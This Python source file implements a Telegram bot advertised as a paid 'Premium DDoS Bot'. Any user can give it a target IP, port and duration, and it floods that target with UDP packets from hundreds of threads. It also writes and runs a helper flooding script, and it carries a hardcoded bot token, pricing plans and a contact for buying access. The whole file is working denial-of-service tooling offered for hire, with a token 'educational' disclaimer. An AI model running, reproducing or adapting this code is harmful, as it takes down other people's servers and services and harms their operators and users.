#!/usr/bin/python3

import telebot
import subprocess
import datetime
import os
import time
import threading
import socket

# insert your Telegram bot token here
bot = telebot.TeleBot('8696545740:AAEgSow5hbPtJGd865wbYciRqncLtQg7eOU')

# No admin restrictions - everyone can use
# No user file needed
# No approval system

# File to store command logs (optional)
LOG_FILE = "log.txt"

# Cooldown dictionary (optional - set to 0 for no cooldown)
bgmi_cooldown = {}
COOLDOWN_TIME = 0  # 0 = no cooldown

# Function to log command
def log_command(user_id, target, port, time):
    user_info = bot.get_chat(user_id)
    username = user_info.username if user_info.username else f"UserID: {user_id}"
    
    with open(LOG_FILE, "a") as file:
        file.write(f"Username: {username}\nTarget: {target}\nPort: {port}\nTime: {time}\n\n")

# Function to record command logs
def record_command_logs(user_id, command, target=None, port=None, time=None):
    log_entry = f"UserID: {user_id} | Time: {datetime.datetime.now()} | Command: {command}"
    if target:
        log_entry += f" | Target: {target}"
    if port:
        log_entry += f" | Port: {port}"
    if time:
        log_entry += f" | Time: {time}"
    
    with open(LOG_FILE, "a") as file:
        file.write(log_entry + "\n")

# Attack function using UDP flood
def run_udp_attack(target, port, duration, threads=500):
    """Run UDP flood attack"""
    try:
        packet = b"X" * 1024  # 1KB packet
        end_time = time.time() + duration
        count = 0
        lock = threading.Lock()
        
        def flood():
            nonlocal count
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            while time.time() < end_time:
                try:
                    sock.sendto(packet, (target, port))
                    with lock:
                        count += 1
                except:
                    pass
            sock.close()
        
        for _ in range(threads):
            threading.Thread(target=flood, daemon=True).start()
        
        while time.time() < end_time:
            time.sleep(1)
        
        return count
    except Exception as e:
        return str(e)

# Attack function using king binary if exists
def run_king_attack(target, port, duration):
    """Run attack using king binary"""
    try:
        full_command = f"./king {target} {port} {duration} 100"
        subprocess.run(full_command, shell=True, timeout=duration+5)
        return True
    except:
        return False

# Start attack reply
def start_attack_reply(message, target, port, time):
    user_info = message.from_user
    username = user_info.username if user_info.username else user_info.first_name
    
    response = f"""🔥 {username}, 𝐀𝐓𝐓𝐀𝐂𝐊 𝐒𝐓𝐀𝐑𝐓𝐄𝐃! 🚀

🎯 Target: {target}
🔌 Port: {port}
⏱️ Time: {time} Seconds
📦 Method: UDP FLOOD"""
    bot.reply_to(message, response)

# /attack command - NO PERMISSION REQUIRED
@bot.message_handler(commands=['attack'])
def handle_attack(message):
    user_id = str(message.chat.id)
    
    # Parse command
    command = message.text.split()
    if len(command) == 4:
        target = command[1]
        port = int(command[2])
        duration = int(command[3])
        
        if duration > 300:
            bot.reply_to(message, "❌ Max time is 300 seconds!")
            return
        
        # Log the attack
        record_command_logs(user_id, '/attack', target, port, duration)
        log_command(user_id, target, port, duration)
        
        # Send start message
        start_attack_reply(message, target, port, duration)
        
        # Try king binary first, then UDP flood
        try:
            if os.path.exists("./king"):
                run_king_attack(target, port, duration)
            else:
                run_udp_attack(target, port, duration, 500)
        except Exception as e:
            bot.reply_to(message, f"❌ Attack error: {str(e)}")
            return
        
        response = f"✅ Attack Finished!\n🎯 Target: {target}\n🔌 Port: {port}\n⏱️ Time: {duration}s"
        bot.reply_to(message, response)
    else:
        response = """✅ Usage: /attack <target> <port> <time>

Example: /attack 34.0.8.120 26223 60

Available commands:
/attack - Start DDoS attack
/help - Show help
/status - Check bot status"""
        bot.reply_to(message, response)

# /status command
@bot.message_handler(commands=['status'])
def show_status(message):
    response = """🤖 BOT STATUS

✅ Bot is Running
✅ No Permission Required
✅ Everyone Can Use

Commands:
/attack <IP> <PORT> <TIME>
/help - Show Help
/status - Bot Status"""
    bot.reply_to(message, response)

# /help command
@bot.message_handler(commands=['help'])
def show_help(message):
    help_text = """🤖 AVAILABLE COMMANDS:

💥 /attack <IP> <PORT> <TIME> - Start DDoS Attack
💥 /status - Check Bot Status
💥 /help - Show This Help

📝 Example:
/attack 34.0.8.120 26223 60

⚠️ Use Responsibly!
Buy: @kingthenos_bhai"""
    bot.reply_to(message, help_text)

# /start command
@bot.message_handler(commands=['start'])
def welcome_start(message):
    user_name = message.from_user.first_name
    response = f"""🔥 WELCOME {user_name}! 🔥

🚀 This is a Premium DDoS Bot
✅ NO PERMISSION REQUIRED
✅ Everyone Can Use

📝 Commands:
/attack <IP> <PORT> <TIME>
/help - Show All Commands

Buy Access: @kingthenos_bhai"""
    bot.reply_to(message, response)

# /rules command
@bot.message_handler(commands=['rules'])
def show_rules(message):
    response = """⚠️ RULES ⚠️

1. Don't overuse the bot
2. Use responsibly
3. For educational purposes only
4. Buy access: @kingthenos_bhai"""
    bot.reply_to(message, response)

# /plan command
@bot.message_handler(commands=['plan'])
def show_plan(message):
    response = """💸 PRICING PLANS 💸

VIP 🌟:
- Attack Time: 300 seconds
- No Cooldown
- Unlimited Attacks

Prices:
3 days → ₹200
Week → ₹300
Month → ₹500

Buy: @kingthenos_bhai"""
    bot.reply_to(message, response)

# Create king binary if not exists (simple UDP flood)
def create_king_binary():
    if not os.path.exists("./king"):
        king_script = """#!/usr/bin/env python3
import socket, sys, time, threading
ip, port, dur, th = sys.argv[1], int(sys.argv[2]), int(sys.argv[3]), int(sys.argv[4])
pkt = b"X" * 1024
end = time.time() + dur
cnt = 0
lock = threading.Lock()
def flood():
    global cnt
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    while time.time() < end:
        try:
            s.sendto(pkt, (ip, port))
            with lock: cnt += 1
        except: pass
    s.close()
for _ in range(int(th)):
    threading.Thread(target=flood, daemon=True).start()
while time.time() < end:
    time.sleep(1)
print(f"Total packets: {cnt}")
"""
        with open("king", "w") as f:
            f.write(king_script)
        os.chmod("king", 0o755)

# Create king binary on startup
create_king_binary()

# Start the bot
print("🤖 BOT STARTED - NO PERMISSION REQUIRED!")
print("✅ Everyone can use /attack command")
print("📝 Format: /attack <IP> <PORT> <TIME>")
bot.polling(none_stop=True)